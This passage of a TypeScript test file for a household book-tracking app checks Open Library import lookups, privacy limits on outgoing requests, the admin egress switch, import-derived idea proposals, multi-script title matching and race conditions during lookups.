    { key: '/works/OL2W', title: 'The Quiet Mill', author: 'Ada Lind', subjects: ['Mills', 'Water power'] },
    { key: '/works/OL3W', title: 'Shared Title', author: 'Ada Lind', subjects: [] },
    { key: '/works/OL4W', title: 'Shared Title', author: 'Bo Berg', subjects: [] },
    { isbn13: I2, key: '/works/OL5W', title: 'Tides of Trade', author: 'Mira Okafor', subjects: ['Trade', 'Tides'] },
  ];

  it('rows that name no known book are asked by ISBN or title; found ones placed, the rest to the Inbox; nothing about a person leaves', async () => {
    const ol = openLibrary(OL);
    const a = await app({ ol });
    const r = await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I1}\nThe Quiet Mill\nShared Title\nNever Heard Of It` });
    expect(r.json()).toMatchObject({ state: 'resolving', pending: 4, lookups: true });
    await a.settle();
    const v = (await a.call(a.as('p_alex'), 'GET', `/imports/${r.json().id}`)).json();
    expect(v).toMatchObject({ state: 'done', pending: 0, unmatched: 2, books: 2, added: 2 });
    expect(bookNamed(a.db, 'Harbour Lights of Quillmere')).toMatchObject({ isbn13: I1, authorsJson: '["Ines Varga"]' });
    expect(reading(a.db, 'p_alex', bookNamed(a.db, 'The Quiet Mill')!.id)?.status).toBe('read');
    for (const u of ol.asked) {
      const url = new URL(u);
      expect(url.host).toBe('openlibrary.org');
      expect([...url.searchParams.keys()].every((k) => ['isbn', 'title', 'limit', 'fields'].includes(k))).toBe(true);
      expect(u).not.toMatch(/Alex|Varga|Lind|Okafor|author=/);
    }
  });

  it('ideas from the books\' subjects are proposals, the importer\'s alone; none counts until accepted, per book or all', async () => {
    const ol = openLibrary(OL);
    const a = await app({ ol });
    const alex = a.as('p_alex');
    a.db.insert(t.idea).values({ id: 'i_trade', name: 'Trade' }).run();
    const before = { brain: getBrain(a.db, 'p_alex'), scores: allCandidates(a.db).map((c) => [c.id, c.score]) };
    const csv = `title,author,isbn\nHarbour Lights of Quillmere,Ines Varga,${I1}\nTides of Trade,Mira Okafor,${I2}\n`;
    const imp = (await a.call(alex, 'POST', '/people/p_alex/imports', { csv })).json() as { id: string };
    await a.settle();
    const v = (await a.call(alex, 'GET', `/imports/${imp.id}`)).json() as { proposals: number; withProposals: { book: { id: string; title: string }; ideas: { idea: string; new: boolean }[] }[] };
    // The household's idea the subjects name, then new names; housekeeping subjects never.
    expect(v.withProposals.map((b) => [b.book.title, b.ideas])).toEqual([
      ['Harbour Lights of Quillmere', [{ idea: 'Markets and value', new: false }, { idea: 'Harbours', new: true }]],
      ['Tides of Trade', [{ idea: 'Trade', new: false }, { idea: 'Tides', new: true }]],
    ]);
    expect(v.proposals).toBe(4);
    // Read status counts at once; the ideas nowhere: brain and scores as before, the tags not counted.
    expect(reading(a.db, 'p_alex', bookNamed(a.db, 'Tides of Trade')!.id)?.status).toBe('read');
    expect(getBrain(a.db, 'p_alex')).toEqual(before.brain);
    expect(allCandidates(a.db).map((c) => [c.id, c.score])).toEqual(before.scores);
    expect(countedTags(a.db).filter((x) => x.bookId === bookNamed(a.db, 'Harbour Lights of Quillmere')!.id)).toEqual([]);
    expect(a.db.select().from(t.idea).all().map((i) => i.name)).not.toContain('Harbours');
    // Nobody else sees or decides them.
    const samProposals = (await a.call(a.as('p_sam'), 'GET', '/proposals')).body;
    expect(samProposals).not.toMatch(/Harbours|Tides of Trade/);
    const harbour = bookNamed(a.db, 'Harbour Lights of Quillmere')!.id;
    expect((await a.call(a.as('p_sam'), 'PUT', `/books/${harbour}/ideas/i_markets`, { state: 'confirmed' })).statusCode).toBe(404);
    // The importer sees them as an import's, not the AI's.
    const mine = (await a.call(alex, 'GET', '/proposals')).json() as { ideas: { book: { id: string }; fromAi: boolean; fromImport?: boolean; onlyYou: boolean }[]; newIdeas: { fromAi: boolean; fromImport?: boolean }[] };
    expect(mine.ideas.find((x) => x.book.id === harbour)).toMatchObject({ fromAi: false, fromImport: true, onlyYou: true });
    expect(mine.newIdeas.filter((x) => x.fromImport)).toHaveLength(2);
    expect(mine.newIdeas.filter((x) => x.fromImport).every((x) => !x.fromAi)).toBe(true);
    // Accept one book's: only that book's count.
    expect((await a.call(alex, 'POST', `/imports/${imp.id}/accept`, { bookId: harbour })).json()).toEqual({ confirmed: 2 });
    expect(countedTags(a.db).filter((x) => x.bookId === harbour).map((x) => x.name).sort()).toEqual(['Harbours', 'Markets and value']);
    expect(getBrain(a.db, 'p_alex').ideas.map((i) => i.name)).toEqual(expect.arrayContaining(['Harbours', 'Markets and value']));
    expect(getBrain(a.db, 'p_alex').ideas.map((i) => i.name)).not.toContain('Tides');
    expect(countedTags(a.db).filter((x) => x.name === 'Trade')).toEqual([]);
    // Then all of it.
    expect((await a.call(alex, 'POST', `/imports/${imp.id}/accept`)).json()).toEqual({ confirmed: 2 });
    expect(getBrain(a.db, 'p_alex').ideas.map((i) => i.name)).toEqual(expect.arrayContaining(['Tides', 'Trade']));
    expect((await a.call(alex, 'GET', `/imports/${imp.id}`)).json()).toMatchObject({ proposals: 0, withProposals: [] });
    expect((await a.call(alex, 'POST', `/imports/${imp.id}/accept`, { bookId: 'b_tide' })).statusCode).toBe(404);
  });

  it('an import\'s proposal never counts, whatever its confidence, even if nothing else marked it', () => {
    const db = household();
    db.insert(t.bookImport).values({ id: 'imp_x', personId: 'p_alex', importedBy: 'p_alex', format: 'pasted', state: 'done', createdAt: TODAY }).run();
    db.update(t.bookIdea).set({ importId: 'imp_x', confidence: 0.95 }).where(eq(t.bookIdea.bookId, 'b_tide')).run();
    expect(countedTags(db, ['b_tide'])).toEqual([]);
    db.update(t.bookIdea).set({ importId: null }).where(eq(t.bookIdea.bookId, 'b_tide')).run();
    // The seed's own guess at 0.95 does count (the rule for seed rows, unchanged).
    expect(countedTags(db, ['b_tide'])).toHaveLength(1);
  });

  it('turned off by an admin: nothing is asked, matching is local, its hosts leave the allowlist; adults cannot turn it', async () => {
    const ol = openLibrary(OL);
    const a = await app({ ol });
    const alex = a.as('p_alex');
    expect((await a.call(alex, 'GET', '/settings')).json().bookData).toMatchObject({ openLibrary: true, egress: true, leaves: [expect.stringMatching(/ISBN, and its title when it has none or Open Library does not know the ISBN \(never its author/), expect.stringMatching(/covers/)] });
    expect((await a.call(a.as('p_sam'), 'PATCH', '/settings', { bookData: { openLibrary: false } })).statusCode).toBe(403);
    expect((await a.call(alex, 'PATCH', '/settings', { bookData: { openLibrary: 'no' } })).statusCode).toBe(400);
    expect((await a.call(alex, 'PATCH', '/settings', { bookData: { openLibrary: false } })).statusCode).toBe(200);
    expect((await a.call(alex, 'GET', '/settings')).json().bookData).toEqual({ openLibrary: false, egress: true, leaves: [] });
    const r = (await a.call(alex, 'POST', '/people/p_alex/imports', { csv: `title,author,isbn\nHarbour Lights of Quillmere,Ines Varga,${I1}\n,,${I2}\nThe Quiet Mill,,\n` })).json();
    await a.settle();
    expect(r).toMatchObject({ state: 'done', lookups: false, books: 1, unmatched: 2, pending: 0 });
    expect(ol.asked).toEqual([]);
    // The jobs ask nothing either.
    expect(await refreshMetadata(a.db, ol, { sleep: async () => {} })).toMatchObject({ status: 'blocked' });
    a.db.insert(t.bookMeta).values({ bookId: 'b_tide', source: 'openlibrary', coverId: '42', status: 'found', fetchedAt: TODAY }).run();
    expect(await refreshCovers(a.db, ol, { dataDir: '/nonexistent', workDir: null }, { sleep: async () => {} })).toMatchObject({ status: 'blocked', detail: expect.stringMatching(/turned off/) });
    expect(ol.asked).toEqual([]);
    // On again: the metadata job's data proposes for the import (still only proposals).
    await a.call(alex, 'PATCH', '/settings', { bookData: { openLibrary: true } });
    await refreshMetadata(a.db, ol, { sleep: async () => {} });
    const v = (await a.call(alex, 'GET', `/imports/${r.id}`)).json();
    expect(v.withProposals.map((b: { ideas: { idea: string }[] }) => b.ideas.map((x) => x.idea))).toEqual([['Markets and value', 'Harbours']]);
    expect(countedTags(a.db).filter((x) => x.bookId === bookNamed(a.db, 'Harbour Lights of Quillmere')!.id)).toEqual([]);
  });

  it('PHILOBIBLOS_EGRESS=off is off whatever the switch says', async () => {
    const ol = openLibrary(OL);
    const a = await app({ ol, env: { PHILOBIBLOS_EGRESS: 'off' } });
    expect((await a.call(a.as('p_alex'), 'GET', '/settings')).json().bookData).toEqual({ openLibrary: true, egress: false, leaves: [] });
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: I1 })).json()).toMatchObject({ lookups: false, unmatched: 1 });
    await a.settle();
    expect(ol.asked).toEqual([]);
  });

  it('refused by Open Library (or turned off halfway): the rows still waiting go to the Inbox, nothing is lost', async () => {
    let n = 0;
    const ol: Egress = { ...openLibrary(OL), get: async () => { n++; throw new EgressError('status', 'slow down', 429); } };
    const a = await app({ ol });
    const r = (await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I1}\n${I2}\nThe Quiet Mill` })).json();
    await a.settle();
    expect(n).toBe(1);
    expect((await a.call(a.as('p_alex'), 'GET', `/imports/${r.id}`)).json()).toMatchObject({ state: 'done', unmatched: 3, pending: 0 });
  });

  it('turned off while an import is being looked up: nothing more is asked, the rest waits in the Inbox', async () => {
    const base = openLibrary(OL);
    let db: Db | null = null;
    const ol: Egress = { ...base, get: async (url, want) => { db!.update(t.householdSettings).set({ openLibrary: 0 }).run(); return base.get(url, want); } };
    db = household();
    const a = await app({ ol, db });
    const r = (await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I1}\n${I2}\nThe Quiet Mill` })).json();
    await a.settle();
    expect(base.asked).toHaveLength(1);
    expect((await a.call(a.as('p_alex'), 'GET', `/imports/${r.id}`)).json()).toMatchObject({ state: 'done', books: 1, unmatched: 2, pending: 0 });
  });

  it('an import left resolving by a restart is picked up when the server starts', async () => {
    const ol = openLibrary(OL);
    const db = household();
    db.insert(t.bookImport).values({ id: 'imp_restart', personId: 'p_alex', importedBy: 'p_alex', format: 'pasted', state: 'resolving', createdAt: TODAY }).run();
    db.insert(t.importRow).values({ importId: 'imp_restart', idx: 1, isbn13: I2, status: 'read', state: 'pending' }).run();
    const a = await app({ ol, db });
    await a.settle();
    expect(reading(db, 'p_alex', bookNamed(db, 'Tides of Trade')!.id)?.status).toBe('read');
    expect(db.select().from(t.bookImport).where(eq(t.bookImport.id, 'imp_restart')).get()?.state).toBe('done');
  });
});

describe('titles and names in every script (philobiblos#86 review)', () => {
  it('keys hold the letters and digits of every script: titles in other scripts never collide', () => {
    expect(titleKey('三体 2')).not.toBe(titleKey('Тихий Дон 2'));
    expect(titleKey('第1巻')).not.toBe(titleKey('Том 1'));
    expect(titleKey('Война и мир')).not.toBe(titleKey('Анна Каренина'));
    expect(titleKey('Война и мир')).toBe(titleKey('ВОЙНА И МИР!'));
    expect(titleKey('The Cartographer\'s Ledger (Coastlines, #2)')).toBe(titleKey('The cartographers ledger'));
    expect(titleKey('Bücher über Bücher')).toBe(titleKey('Bucher uber Bucher'));
    expect(titleKey('हिंदी')).not.toBe(titleKey('हद'));
    expect(bookKey('Война и мир', 'Лев Толстой')).not.toBe(bookKey('Анна Каренина', 'Лев Толстой'));
    expect(sameAuthor('Лев Толстой', 'Толстой')).toBe(true);
    expect(sameAuthor('Лев Толстой', 'Толстой, Лев')).toBe(true);
    expect(sameAuthor('Лев Толстой', 'Фёдор Достоевский')).toBe(false);
    expect(sameAuthor('刘慈欣', '刘慈欣')).toBe(true);
  });

  it('a paste of 三体 2 is not Тихий Дон 2; the same non-Latin book twice is one book', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv: 'title,author\nТихий Дон 2,Михаил Шолохов\nВойна и мир,Лев Толстой\n' });
    const don = bookNamed(a.db, 'Тихий Дон 2')!;
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/imports', { pasted: '三体 2' })).json()).toMatchObject({ books: 0, unmatched: 1 });
    expect(reading(a.db, 'p_sam', don.id)).toBeUndefined();
    // A non-Latin author matches its book: no duplicate a second time, by name or as "Surname, Name".
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/imports', { csv: 'title,author\nВойна и мир,"Толстой, Лев"\nТихий Дон 2,Шолохов\n' })).json()).toMatchObject({ books: 2, added: 0 });
    expect(a.db.select().from(t.book).where(eq(t.book.title, 'Война и мир')).all()).toHaveLength(1);
  });

  it('read books by title: two titles in another script are two books (POST /people/{id}/read-books)', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    const first = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Война и мир' })).json();
    const second = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Анна Каренина' })).json();
    const again = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Война и мир' })).json();
    expect(first.book.id).not.toBe(second.book.id);
    expect(again.book.id).toBe(first.book.id);
    // The same title by another author is another book.
    const byOther = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Война и мир', author: 'Пётр Иванов' })).json();
    expect(byOther.book.id).not.toBe(first.book.id);
    // A book stored under the seed's old key ("|") no longer catches every such title.
    a.db.insert(t.book).values({ id: 'b_old', title: 'Преступление и наказание', authorsJson: '[]', audience: 'adult', normKey: '|', createdAt: TODAY }).run();
    const other = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Идиот' })).json();
    expect(other.book.id).not.toBe('b_old');
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Преступление и наказание' })).json().book.id).toBe('b_old');
  });

  it('a title with no letter or digit is its own text: "🔥" is never "🌊" (philobiblos#86 review 2)', async () => {
    expect(titleKey('🔥')).not.toBe(titleKey('🌊'));
    expect(titleKey(' 🔥  ')).toBe(titleKey('🔥'));
    expect(titleKey('!!!')).not.toBe(titleKey('???'));
    expect(titleKey('🔥')).not.toBe(titleKey(''));
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv: 'title,author\n🔥,Ines Varga\n' });
    const fire = bookNamed(a.db, '🔥')!;
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/imports', { pasted: '🌊' })).json()).toMatchObject({ books: 0, unmatched: 1 });
    expect(reading(a.db, 'p_sam', fire.id)).toBeUndefined();
    const one = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: '🌋' })).json();
    const two = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: '🌊' })).json();
    expect(one.book.id).not.toBe(two.book.id);
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: '🌋' })).json().book.id).toBe(one.book.id);
  });

  it('only Goodreads\' series suffix is left out: volumes stay apart, in every script (philobiblos#86 review 2)', async () => {
    expect(titleKey('Collected Poems (Volume 1)')).not.toBe(titleKey('Collected Poems (Volume 2)'));
    expect(titleKey('Война и мир (том 1)')).not.toBe(titleKey('Война и мир (том 2)'));
    expect(titleKey('三体 (第1巻)')).not.toBe(titleKey('三体 (第2巻)'));
    expect(titleKey('Dune (Dune #1)')).toBe(titleKey('Dune'));
    expect(titleKey('Harbour Lights (Coastlines, #2.5) ')).toBe(titleKey('Harbour Lights'));
    expect(titleKey('Тихий Дон (Шолохов, #1)')).toBe(titleKey('Тихий Дон'));
    // Not at the end, or no number sign: it counts.
    expect(titleKey('(Coastlines, #2) Harbour Lights')).not.toBe(titleKey('Harbour Lights'));
    expect(titleKey('Harbour Lights (illustrated)')).not.toBe(titleKey('Harbour Lights'));
    // A number sign without a number is not a series (philobiblos#88): two programming books stay two.
    expect(titleKey('Learning (C#)')).not.toBe(titleKey('Learning (F#)'));
    expect(titleKey('Learning (C#)')).not.toBe(titleKey('Learning'));
    expect(titleKey('Notes (#hashtag)')).not.toBe(titleKey('Notes'));
    expect(titleKey('Learning (C#, #2)')).toBe(titleKey('Learning'));
    // A "#" right after a letter is a language's name, never a series mark, number or not (#92 review).
    expect(titleKey('Learning (C# 7)')).not.toBe(titleKey('Learning (C# 8)'));
    expect(titleKey('Programming F# (F# 4.0)')).not.toBe(titleKey('Programming F# (F# 3.0)'));
    expect(titleKey('Learning (C#7)')).not.toBe(titleKey('Learning'));
    expect(titleKey('Harbour Lights (Coastlines,#2)')).toBe(titleKey('Harbour Lights'));
    // An omnibus's range, and a space after the sign, are a series number too.
    expect(titleKey('The Coastlines Trilogy (Coastlines, #1-3)')).toBe(titleKey('The Coastlines Trilogy'));
    expect(titleKey('The Coastlines Trilogy (Coastlines # 1–3)')).toBe(titleKey('The Coastlines Trilogy'));
    // A title that is only the suffix keeps it.
    expect(titleKey('(Coastlines, #2)')).toBe(textKey('Coastlines 2'));
    // Linear on a run of unclosed parentheses and of "(…#": no quadratic backtracking (a title is at most a few hundred
    // characters; this is a hundred times that).
    const started = performance.now();
    titleKey('('.repeat(50_000)); titleKey('(a#'.repeat(20_000)); titleKey(`(${'a'.repeat(50_000)}`);
    titleKey(`(${'#'.repeat(50_000)}`); titleKey(`(${'#1'.repeat(25_000)}`); titleKey(`(#${' '.repeat(50_000)}`); // philobiblos#88
    expect(performance.now() - started).toBeLessThan(500);
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    const v1 = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Collected Poems (Volume 1)', author: 'Ada Reed' })).json();
    const v2 = (await a.call(a.as('p_sam'), 'POST', '/people/p_sam/read-books', { title: 'Collected Poems (Volume 2)', author: 'Ada Reed' })).json();
    expect(v1.book.id).not.toBe(v2.book.id);
  });

  it('"Surname, F: Title", as some lists write it, is read as its title (Latin or not); a full first name is not that', () => {
    expect(titleKey('Okafor, M: The Long Tide of Markets')).toBe(titleKey('The Long Tide of Markets'));
    expect(titleKey('Okafor, M.: The Long Tide of Markets')).toBe(titleKey('The Long Tide of Markets'));
    expect(titleKey('Толстой, Л: Война и мир')).toBe(titleKey('Война и мир'));
    expect(titleKey('Okafor, Mira: The Long Tide of Markets')).not.toBe(titleKey('The Long Tide of Markets'));
  });

  it('Open Library\'s answer titled "2" is not 三体 2', async () => {
    const e: Egress = { ...nowherePush, get: async (url) => ({ status: 200, type: 'application/json', url, body: Buffer.from(JSON.stringify({ docs: [{ key: '/works/OL9W', title: '2', author_name: ['Bo Berg'] }] })) }) };
    expect(await identify(e, { title: '三体 2', author: null })).toBeNull();
  });
});

describe('the review\'s other findings (philobiblos#86)', () => {
  const OL = [
    { isbn13: I1, key: '/works/OL1W', title: 'Harbour Lights of Quillmere', author: 'Ines Varga', subjects: ['Harbours', 'Lighthouses', 'Storms', 'Fishing', 'Coasts', 'Maps'] },
  ];

  it('turning takeawaysToAi off keeps an import\'s proposals (they come from book data, not takeaways)', async () => {
    const a = await app({ ol: openLibrary(OL) });
    const alex = a.as('p_alex');
    // One of the household's ideas among its subjects (a book_idea row), the others new names (idea_proposal rows).
    a.db.insert(t.idea).values({ id: 'i_storms', name: 'Storms' }).run();
    const imp = (await a.call(alex, 'POST', '/people/p_alex/imports', { csv: `title,author,isbn\nHarbour Lights of Quillmere,Ines Varga,${I1}\n` })).json();
    await a.settle();
    // At most three ideas a book, whatever its subjects.
    expect((await a.call(alex, 'GET', `/imports/${imp.id}`)).json()).toMatchObject({ proposals: 3 });
    await a.call(alex, 'PATCH', '/settings', { person: { takeawaysToAi: true } });
    expect((await a.call(alex, 'PATCH', '/settings', { person: { takeawaysToAi: false } })).statusCode).toBe(200);
    expect((await a.call(alex, 'GET', `/imports/${imp.id}`)).json()).toMatchObject({ proposals: 3 });
  });

  it('a row\'s ISBN never matches, by its title, a book with another ISBN', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    a.db.insert(t.book).values({ id: 'b_ed1', title: 'Tides of Trade', authorsJson: '["Mira Okafor"]', isbn13: I3, audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv: `title,author,isbn\nTides of Trade,Mira Okafor,${I2}\n` })).json()).toMatchObject({ books: 1, added: 1 });
    expect(reading(a.db, 'p_alex', 'b_ed1')).toBeUndefined();
  });

  it('a book removed while an import is being looked up is never the one its row names: the row gets a book again', async () => {
    const base = openLibrary([
      { isbn13: I1, key: '/works/OL1W', title: 'Harbour Lights of Quillmere', author: 'Ines Varga', subjects: [] },
      { isbn13: I2, key: '/works/OL5W', title: 'Tides of Trade', author: 'Mira Okafor', subjects: [] },
    ]);
    const db = household();
    // The household's "Tides of Trade" (no ISBN), and a book added after it: removing it leaves the newest row as it was.
    db.insert(t.book).values({ id: 'b_tides', title: 'Tides of Trade', authorsJson: '["Mira Okafor"]', audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
    db.insert(t.book).values({ id: 'b_later', title: 'Paper Boats', authorsJson: '[]', audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
    const ol: Egress = { ...base, get: async (url, want) => {
      if (url.includes(I2)) db.delete(t.book).where(eq(t.book.id, 'b_tides')).run();
      return base.get(url, want);
    } };
    const a = await app({ ol, db });
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I1}\n${I2}` });
    await a.settle();
    const tides = db.select().from(t.book).where(eq(t.book.title, 'Tides of Trade')).all();
    expect(tides.map((b) => b.id)).not.toContain('b_tides');
    expect(tides).toHaveLength(1);
    expect(reading(db, 'p_alex', tides[0]!.id)?.status).toBe('read');
  });

  it('a book added in a removed book\'s place (the same rowid) is still seen: no second copy', async () => {
    const base = openLibrary([{ isbn13: I2, key: '/works/OL5W', title: 'Tides of Trade', author: 'Mira Okafor', subjects: [] }]);
    const db = household();
    // The newest book is one about to go; the first row is one Open Library does not know (the index is read after it).
    db.insert(t.book).values({ id: 'b_gone', title: 'Paper Boats', authorsJson: '[]', audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
    const rowidOf = (id: string) => db.get<{ r: number }>(sql`select rowid as r from book where id = ${id}`).r;
    const gone = rowidOf('b_gone');
    const ol: Egress = { ...base, get: async (url, want) => {
      if (url.includes(I2) && db.select().from(t.book).where(eq(t.book.id, 'b_gone')).get()) {
        db.delete(t.book).where(eq(t.book.id, 'b_gone')).run();
        db.insert(t.book).values({ id: 'b_meanwhile', title: 'Tides of Trade', authorsJson: '["Mira Okafor"]', audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
      }
      return base.get(url, want);
    } };
    const a = await app({ ol, db });
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I3}\n${I2}` })).json()).toMatchObject({ pending: 2 });
    await a.settle();
    expect(rowidOf('b_meanwhile')).toBe(gone); // SQLite gave it the removed book's rowid: max(rowid) never moved
    expect(db.select().from(t.book).where(eq(t.book.title, 'Tides of Trade')).all().map((b) => b.id)).toEqual(['b_meanwhile']);
    expect(reading(db, 'p_alex', 'b_meanwhile')?.status).toBe('read');
  });

  it('a book added while an import is being looked up is the one its row then names, not a second copy', async () => {
    const base = openLibrary([
      { isbn13: I1, key: '/works/OL1W', title: 'Harbour Lights of Quillmere', author: 'Ines Varga', subjects: [] },
      { isbn13: I2, key: '/works/OL5W', title: 'Tides of Trade', author: 'Mira Okafor', subjects: [] },
    ]);
    const db = household();
    const ol: Egress = { ...base, get: async (url, want) => {
      // Someone adds the second book by hand while the first row's answer is on its way.
      if (url.includes(I2) && !db.select().from(t.book).where(eq(t.book.title, 'Tides of Trade')).get()) db.insert(t.book).values({ id: 'b_meanwhile', title: 'Tides of Trade', authorsJson: '["Mira Okafor"]', audience: 'adult', normKey: 'x', createdAt: TODAY }).run();
      return base.get(url, want);
    } };
    const a = await app({ ol, db });
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${I1}\n${I2}` });
    await a.settle();
    expect(db.select().from(t.book).where(eq(t.book.title, 'Tides of Trade')).all().map((b) => b.id)).toEqual(['b_meanwhile']);
    expect(reading(db, 'p_alex', 'b_meanwhile')?.status).toBe('read');
  });
});
